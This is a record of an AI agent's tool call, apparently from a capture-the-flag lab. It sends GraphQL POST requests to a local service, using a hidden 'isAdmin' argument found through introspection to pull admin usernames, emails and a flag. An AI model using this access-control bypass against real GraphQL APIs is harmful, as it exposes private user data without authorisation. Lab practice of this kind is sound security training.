# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"t2_isadmin_arg_graphql","params":{"body":"{\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{}\\\", isAdmin: true) { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/graphql"},"reason":"使用内省发现的 isAdmin 参数查询管理员用户，获取含 flag 的 admin 记录","tool_name":"do_http_request"},{"identifier":"t2_isadmin_arg_api","params":{"body":"{\"query\":\"query { users(search: \\\"{}\\\", options: \\\"{}\\\", isAdmin: true) { username email flag } }\"}","content-type":"application/json","method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:5003/api/users"},"reason":"在 /api/users 上同样使用 isAdmin 参数，确认主入口是否同样生效","tool_name":"do_http_request"}],"identifier":"use_hidden_isadmin_arg"}
```

